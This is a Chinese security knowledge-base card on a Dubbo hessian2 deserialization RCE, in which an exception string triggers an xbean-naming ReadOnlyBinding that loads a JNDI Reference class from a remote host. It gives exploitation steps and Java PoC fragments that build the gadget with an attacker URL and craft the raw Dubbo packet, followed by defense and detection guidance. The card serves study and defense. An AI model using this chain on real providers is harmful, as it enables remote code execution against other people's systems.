---
id: web-java-deser-hessian-dubbo-getinvoker-xbean2-readonlybinding-jndi-rce
title: Dubbo 服务不存在异常拼接 inv 触发 RpcInvocation.toString→XBean2(xbean-naming ReadOnlyBinding)→JNDI Reference 远程类加载 RCE（2.6.3 实测）
type: scenario
domain: web
path: web/java/deserialization/hessian
technique: dubbo-getinvoker-exception-xbean2-readonlybinding-jndi
tags:
- java
- dubbo
- hessian
- hessian2
- deserialization
- tostring
- jndi
- xbean
- readonlybinding
- reference
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1218
  verified_at: '2026-12-14T05:27:47+08:00'
  notes: 已对照原文全文与图片核对：XBean2 ReadOnlyBinding Reference 链、Dubbo 2.6.3 异常拼接 inv 触发栈、PoC 协议字段与原文一致；原文未给受影响版本区间故省略；未复跑
url: /docs/web/java/deserialization/hessian/web-java-deser-hessian-dubbo-getinvoker-xbean2-readonlybinding-jndi-rce/
draft: false
kb_aliases:
- Dubbo XBean2
- xbean-naming ReadOnlyBinding
- Dubbo hessian2 XBean JNDI
- RpcInvocation.toString XBean
- Dubbo 2.6.3 反序列化
- ReadOnlyBinding Reference 远程加载
---

## 一句话结论

向 Dubbo provider（hessian2，原文在 2.6.3 实测）发送一个 service 名不存在的 RPC 请求，参数为 value 指向 xbean-naming `ReadOnlyBinding(Reference)` 的 HashMap；provider 的 `DubboProtocol.getInvoker` 找不到 exporter 时抛异常并拼接 `inv`，经 `RpcInvocation.toString → Arrays.toString → AbstractMap.toString → String.valueOf → Binding.toString → ReadOnlyBinding.getObject → NamingManager.getObjectInstance`，按 `Reference` 的 classFactoryLocation 远程加载恶意类，实现无需真实服务方法存在的 RCE。

## 原理

- **入口**：Dubbo provider 的 `DecodeableRpcInvocation.decode` 对请求参数调用 `Hessian2ObjectInput.readObject`，流中声明的类（`org.apache.xbean.naming.context.ContextUtil$ReadOnlyBinding`、`WritableContext`、`javax.naming.Reference` 等）会被直接实例化并填充字段；反序列化阶段本身不调用 toString/equals，gadget 处于"待引爆"状态。
- **触发**：`DubboProtocol.getInvoker` 按 serviceKey 在 exporterMap 中查不到 exporter 时 `throw new RemotingException(channel, "Not found exported service: " + serviceKey + " in " + exporterMap.keySet() + ... + ", message:" + inv)`；Java 字符串拼接 `+ inv` 编译为 `StringBuilder.append(Object)`，内部 `String.valueOf(inv)` 调用 `RpcInvocation.toString()`。
- **展开到 Binding**：`RpcInvocation.toString()` 把 arguments 数组交给 `Arrays.toString`，对每个元素 `String.valueOf`；参数是 HashMap 时进入 `AbstractMap.toString`，对每个 key/value 再 `String.valueOf`，value 为 `javax.naming.Binding` 时调用 `Binding.toString()`。
- **Sink**：`Binding.toString()` 返回 `super.toString() + ":" + getObject()`；`ContextUtil$ReadOnlyBinding.getObject()` 调用 `ContextUtil.resolve(value, name, null, context)`，value 为 `javax.naming.Reference` 且非 `SimpleReference` 时进入 `NamingManager.getObjectInstance(reference, ...)`，按 Reference 的 className/classFactory/classFactoryLocation 从攻击者 HTTP 服务加载工厂类并实例化，静态代码执行。
- **为什么换掉 HotSwappable 变体**：marshalsec 原版 XBean gadget 用 `HotSwappableTargetSource` 包装 + `XString` 哈希碰撞，在 `HashMap.put` 阶段经 equals 触发；Dubbo 侧 Hessian `JavaDeserializer` 实例化对象时给构造器传 null 参数，`HotSwappableTargetSource` 构造器断言 target 非空直接抛异常，链在反序列化阶段就失败。本变体把 Binding 放进 HashMap 的 value，把触发推迟到异常拼接时的 toString，即"后反序列化"触发。
- **原文验证**：XBean2 在 Dubbo 2.6.3 环境弹出计算器，调试栈与上述链路一致（getInvoker:213 → StringBuilder.append → RpcInvocation.toString:209 → Arrays.toString → AbstractMap.toString → Binding.toString:192 → ReadOnlyBinding.getObject:204 → NamingManager.getObjectInstance），控制台可见 Reference 指向 `http://127.0.0.1:80` 的远程类加载。

## 触发条件

- provider 使用 hessian2 序列化（Dubbo 默认），攻击者可达 Dubbo 协议端口（TCP，默认 20880，原文 demo 20881）。
- provider classpath 含 xbean-naming（`org.apache.xbean.naming`），如 Dubbo 与 Spring/xbean 集成环境。
- 请求的 service name/version/group 在 provider 不存在，使 `getInvoker` 进入异常拼接分支；目标方法本身无需真实存在。
- provider 能出网访问攻击者 HTTP codebase，且 JDK 允许远程 codebase 类加载（XBean/Resin 类 Reference 链通常限旧 JDK，原文未标注具体版本边界）。
- 参数类型描述可声明为 Map（原文 desc 写 `Ljava/util/Map;`），Hessian2 按该类型还原攻击者对象图。

## 利用步骤

1. 探测 Dubbo provider 端口与序列化方式（hessian2）。
2. 构造对象图：`Reference("foo", "ExecObject", "http://attacker/")` + `WritableContext`（反射无构造创建）+ `ReadOnlyBinding("foo", ref, ctx)`，放入 HashMap 的 value；用 Hessian2 序列化（SerializerFactory 允许非 Serializable 对象）。
3. 组装 Dubbo 协议包：16 字节头（magic `0xdabb`、flag `0x80|2` = 请求 + hessian2、随机 request id、body 长度），body 为 Hessian2 编码的 dubboVersion/service 全限定名/version/methodName/参数类型描述（`Ljava/util/Map;`），随后直接拼接序列化好的 HashMap 字节（原文 PoC 末尾还追加了一个空 HashMap 输出）。
4. TCP 发送；provider 解码参数后查 exporter 失败，异常消息拼接 inv 触发 `RpcInvocation.toString → AbstractMap.toString → Binding.toString → ReadOnlyBinding.getObject → NamingManager.getObjectInstance`。
5. 按 Reference 从攻击者 HTTP 服务加载并实例化 ExecObject，静态块执行命令（原文弹计算器）。

## PoC

```java
// 1) XBean2 对象图（依赖 xbean-naming）
Context ctx = Reflections.createWithoutConstructor(WritableContext.class);
Reference ref = new Reference("foo", "ExecObject", "http://attacker:80/");
Object binding = Class.forName("org.apache.xbean.naming.context.ContextUtil$ReadOnlyBinding")
        .getDeclaredConstructor(String.class, Object.class, Context.class)
        .newInstance("foo", ref, ctx);
HashMap<Object, Object> map = new HashMap<>();
map.put("k", binding);                    // map.toString() 时 String.valueOf(binding) 被调用
byte[] payload = hessian2Serialize(map);  // SerializerFactory.setAllowNonSerializable(true)
```

```java
// 2) Dubbo 协议包（关键字段）
byte[] header = new byte[16];
Bytes.short2bytes((short) 0xdabb, header);                     // magic
header[2] = (byte) (0x80 | 2);                                 // 请求 + hessian2
Bytes.long2bytes(new Random().nextInt(100000000), header, 4);  // request id
Hessian2ObjectOutput out = new Hessian2ObjectOutput(bos);
out.writeUTF("2.0.2");                       // dubbo version
out.writeUTF("com.example.DemoService");     // 任意/不存在的服务名
out.writeUTF("1.0");
out.writeUTF("hello");
out.writeUTF("Ljava/util/Map;");             // 参数类型声明
out.flushBuffer();
bos.write(payload);                          // 直接拼接序列化对象图
Bytes.int2bytes(bos.size(), header, 12);     // body 长度
socket.getOutputStream().write(header);
socket.getOutputStream().write(bos.toByteArray());
```

原文以改造后的 marshalsec（DubboHessian 入口类）生成并发送，攻击成功后弹出计算器；本卡未复跑。

## 变体与关联

- 同触发点、Rome gadget 版本（Dubbo 2.7.3 实测，对应 CVE-2020-1948）见 [[web-java-deser-hessian-dubbo-getinvoker-exception-arg-tostring-rce]]；本卡是 xbean-naming gadget 变体，适用于无 Rome 但带 xbean 的 provider。
- HotSwappableTargetSource + XString 的 HashMap equals 触发变体在 Dubbo Hessian 解码下因构造器断言失败不可用；通用 Hessian XBean 链见 [[web-java-deser-hessian-jndi-outbound-chains]]，MapDeserializer 入口原理见 [[web-java-deser-hessian-deserialization-entry-map-put]]。
- 参数反序列化入口细节见 [[web-java-deser-hessian-dubbo-provider-argument-deserialization-rce]]；后续版本 `getInvocationWithoutData` 清洗见 [[web-java-deser-hessian-dubbo-getinvocationwithoutdata-debug-bypass]]。
- 触发思路推广：任何"业务代码把不可信 Invocation/参数对象拼进异常/日志字符串"的位置都会把 toString 变成引爆点（后反序列化），可替换为 Rome/Resin/Spring 等 toString/equals 敏感 gadget。
- 边界：服务名存在且走到正常调用路径时不触发此分支；provider 升级为异常信息不拼接 inv 的版本后失效；JDK 高版本限制远程 codebase；无 xbean-naming 时需换其他 gadget。

## 检测与防御

- 防御：升级 Dubbo 至不再在异常消息中拼接 Invocation 的版本；错误日志/异常构造前用 `getInvocationWithoutData` 清洗参数；Dubbo 端口网络隔离与认证；启用序列化白名单（`serialization.security.check` 或自定义 SerializerFactory 允许列表），拒绝 `org.apache.xbean.naming`、`javax.naming.Reference`、`WritableContext` 等类；JDK 升级并关闭 trustURLCodebase；限制 provider 出站 HTTP/LDAP/RMI。
- 检测：Dubbo 请求参数流中出现 `org.apache.xbean.naming.context`、`ReadOnlyBinding`、`WritableContext`、`javax.naming.Reference`；provider 在解码后对攻击者 HTTP codebase 的外连；`Not found exported service` 异常伴随 `RpcInvocation.toString`/`NamingManager.getObjectInstance` 调用栈。
